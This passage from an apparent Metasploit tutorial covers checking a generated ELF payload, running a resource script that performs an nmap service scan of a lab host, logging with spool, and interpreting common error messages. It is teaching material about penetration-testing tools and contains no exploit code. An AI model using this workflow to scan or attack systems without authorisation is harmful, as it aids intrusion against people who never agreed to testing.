Check the resulting file:

```bash
file payload.elf
```

Example output:

```text
payload.elf: ELF 64-bit LSB pie executable, x86-64, dynamically linked
```

This confirms the file format and architecture reported by the system's `file` utility. It does not prove that the payload will execute successfully.

### Resource script output

Run a resource script:

```bash
msfconsole -q -r enumeration.rc
```

Example output:

```text
[*] Processing enumeration.rc for ERB directives.
resource (enumeration.rc)> workspace -a enumeration-lab
[*] Added workspace: enumeration-lab
resource (enumeration.rc)> workspace enumeration-lab
[*] Workspace: enumeration-lab
resource (enumeration.rc)> db_status
[*] Connected to msf. Connection type: postgresql.
resource (enumeration.rc)> db_nmap -sV -sC 192.168.56.101
[*] Nmap: Starting Nmap scan...
[*] Nmap: Nmap scan report for 192.168.56.101
[*] Nmap: Host is up.
[*] Nmap: PORT   STATE SERVICE VERSION
[*] Nmap: 22/tcp open  ssh     OpenSSH 9.x
[*] Nmap: 80/tcp open  http    Apache httpd 2.4.x
resource (enumeration.rc)> hosts
resource (enumeration.rc)> services
```

The console shows the commands being processed and their output. This makes it easier to identify which step failed if a script does not complete as expected.

### Logging output with spool

Start logging:

```text
spool /tmp/metasploit.log
```

Example output:

```text
[*] Spooling to file /tmp/metasploit.log...
```

Stop logging:

```text
spool off
```

Example output:

```text
[*] Spooling stopped.
```

Inspect the log:

```bash
less /tmp/metasploit.log
```

The file contains the console output captured while spooling was enabled.

### Common errors and what they mean

**Database connection failure**

```text
[-] Failed to connect to the database
```

Metasploit cannot establish its database connection. Check the PostgreSQL service and `msfdb` status.

**Missing required option**

```text
[-] The following options failed to validate:
[-] RHOSTS
```

A required module option has not been configured correctly.

**Target is unreachable**

```text
[-] 192.168.56.101:80 - Connection timed out
```

The target did not respond within the expected time. Check routing, firewall rules, target availability and the selected port.

**Module does not support the requested check**

```text
[*] The target does not support check.
```

The module does not implement a vulnerability check. This is not a vulnerability verdict.

**Module not found**

```text
[-] Failed to load module: auxiliary/example/module
```

Check the module path, spelling, installation and whether custom modules have been reloaded.

**Payload architecture mismatch**

```text
[-] Exploit failed: incompatible architecture
```

The selected payload or target configuration may not match the target architecture. Review the module's supported targets and compatible payloads.

**Session not found**

```text
[-] Invalid session identifier: 1
```

The requested session ID is not currently available. List active sessions before interacting with one.

**Resource script cannot be opened**

```text
[-] Failed to load resource script: automation.rc
```

Check the file path, permissions and whether the file exists.

---

**A note about example output:** Treat these as reading exercises, not expected fingerprints. Metasploit output changes between releases, modules and target configurations. Pay attention to the information being reported, the context around it and what the result proves.

## Official documentation

- [Metasploit Framework Documentation](https://docs.metasploit.com/)
- [Running Metasploit Modules](https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html)
- [Metasploit Database Support](https://docs.metasploit.com/docs/using-metasploit/intermediate/metasploit-database-support.html)
- [Managing Sessions](https://docs.metasploit.com/docs/using-metasploit/basics/managing-sessions.html)
- [How Payloads Work](https://docs.metasploit.com/docs/using-metasploit/basics/how-payloads-work.html)
- [Using Msfvenom](https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html)
- [Meterpreter Documentation](https://docs.metasploit.com/docs/using-metasploit/advanced/meterpreter/meterpreter.html)
- [Pivoting in Metasploit](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)

**By K3ysTr0K3R**
